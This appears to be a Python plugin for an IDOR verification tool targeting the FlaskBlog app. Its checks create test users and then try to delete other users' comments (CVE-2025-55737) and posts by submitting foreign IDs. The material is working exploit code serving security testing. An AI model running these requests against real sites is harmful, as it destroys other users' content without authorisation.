"""FlaskBlog. Versions 2 and 3 use different names for some pages and fields, so both are sent."""

import re

from idor_verifier.prove import Check
from idor_verifier.session import Inconclusive, Session, require, unique

POST_BUTTON = {"postDeleteButton": "", "post_delete_button": ""}
COMMENT_BUTTON = {"commentDeleteButton": "", "comment_delete_button": ""}


class User(Session):
    def sign_up(self, role):
        self.name, password = unique(role), unique("Pw-")
        account = {"username": self.name, "password": password}
        self.post("/signup", form=self.fill("/signup", {
            **account, "email": f"{self.name}@example.com", "passwordConfirm": password}))
        self.cookies.clear()  # signing up can leave a half-open session, so log in from a clean one
        login = "/login/redirect=&"
        self.post(login, form=self.fill(login, account))
        self.posts, self.comments = {}, {}  # {page: number} and {(page, number): text}
        self.home = self.write_post()

    def own_posts(self):
        """{number: address} of the posts on this user's dashboard."""
        page = self.get(f"/dashboard/{self.name}").text
        numbers = re.findall(r'name="post_?id"[^>]*value="(\d+)"', page, re.I)
        links = list(dict.fromkeys(re.findall(r'href="/post/([^"]+)"', page)))
        require(len(numbers) == len(links), "could not read the dashboard")
        return dict(zip(numbers, links))

    def write_post(self):
        title, before = unique("post"), self.own_posts()
        text = {"postTitle": title, "postTags": "lab", "postCategory": "Code",
                "postContent": "x" * 80, "postBanner": b"lab"}
        for page, extra in (("/createpost", {}), ("/create-post", {"postAbstract": "x" * 160})):
            try:
                self.post(page, form=self.fill(page, {**text, **extra}))
                break
            except Inconclusive:
                continue
        new = {number: link for number, link in self.own_posts().items() if number not in before}
        require(len(new) == 1, "could not write a post")
        number, link = new.popitem()
        self.posts[f"/post/{title}-{link}"] = number
        return f"/post/{title}-{link}"


class DeleteComment(Check):
    """Delete another user's comment (CVE-2025-55737)"""
    covers = ("app/routes/post.py:post(commentID)",)

    def create(self, user):
        text, before = unique("comment"), self.offered(user)
        user.post(user.home, form=user.fill(user.home, {"comment": text}))
        new = self.offered(user) - before
        require(len(new) == 1, "could not write a comment")
        id = (user.home, new.pop())
        user.comments[id] = text
        return id

    def offered(self, user):
        """The comments this user is offered a delete button for."""
        return set(re.findall(r'name="comment_?id"[^>]*value="(\d+)"', user.get(user.home).text, re.I))

    def act(self, user, id):
        page, comment = id
        token = user.fill(page, {"comment": ""})
        user.post(page, form={**token, "commentID": comment, "comment_id": comment, **COMMENT_BUTTON})

    def read(self, user):
        page = user.get(user.home).text
        return {id: text for id, text in user.comments.items() if text in page}


class DeletePost(Check):
    """Delete another user's post from its own page"""
    covers = ("app/routes/post.py:post(urlID)",)

    def create(self, user):
        return user.write_post()

    def act(self, user, page):
        user.post(page, form={**user.fill(page, {"comment": ""}), **POST_BUTTON})

    def read(self, user):
        numbers = user.own_posts()
        return {page: "present" for page, number in user.posts.items() if number in numbers}


class DeletePostFromDashboard(Check):
    """Delete another user's post from your own dashboard"""
    covers = ("app/routes/dashboard.py:dashboard(postID)",)

    def create(self, user):
        return user.posts[user.write_post()]

    def act(self, user, number):
        own = f"/dashboard/{user.name}"
        user.post(own, form={**user.fill(own, {"postID": number}), **POST_BUTTON})

    def read(self, user):
        return user.own_posts()


CHECKS = [DeleteComment, DeletePost, DeletePostFromDashboard]
